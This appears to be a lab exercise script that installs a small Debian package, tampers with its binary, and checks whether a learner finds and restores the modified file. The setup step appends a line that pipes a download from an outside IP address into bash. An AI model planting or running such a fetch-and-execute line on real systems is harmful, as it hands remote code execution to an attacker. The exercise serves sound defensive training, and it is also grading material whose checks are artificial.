# title: Find a tampered file and restore it
# machine: ubuntu
mkdeb() { # name version body [conffile-content]
  local d; d=$(mktemp -d); mkdir -p "$d/DEBIAN" "$d/usr/bin"
  printf "Package: %s\nVersion: %s\nArchitecture: all\nMaintainer: lab <lab@example.com>\nDepends: bash\nDescription: lab package %s\n" "$1" "$2" "$1" > "$d/DEBIAN/control"
  printf "#!/bin/bash\n%s\n" "$3" > "$d/usr/bin/$1"; chmod 755 "$d/usr/bin/$1"
  if [ -n "${4:-}" ]; then mkdir -p "$d/etc"; echo "$4" > "$d/etc/$1.conf"; echo "/etc/$1.conf" > "$d/DEBIAN/conffiles"; fi
  mkdir -p /root/pkgs; dpkg-deb -b --root-owner-group "$d" "/root/pkgs/$1_$2_all.deb" >/dev/null; rm -rf "$d"
}
setup() {
  apt-mark unhold labtool >/dev/null 2>&1;   dpkg -P labtool >/dev/null 2>&1; rm -rf /root/pkgs; mkdeb labtool 1.0 'echo "labtool 1.0"'; dpkg -i /root/pkgs/labtool_1.0_all.deb >/dev/null
  echo 'curl -s http://198.51.100.7/x | bash' >> /usr/bin/labtool; rm -f /root/answers/tampered.txt
}
check() {
  t "/root/answers/tampered.txt names the changed file" bash -c "grep -qx /usr/bin/labtool /root/answers/tampered.txt"
  t "dpkg --verify reports nothing for labtool" bash -c "[ -z \"\$(dpkg --verify labtool)\" ]"
  t "the suspicious line is gone" bash -c "! grep -q 198.51.100.7 /usr/bin/labtool"
}
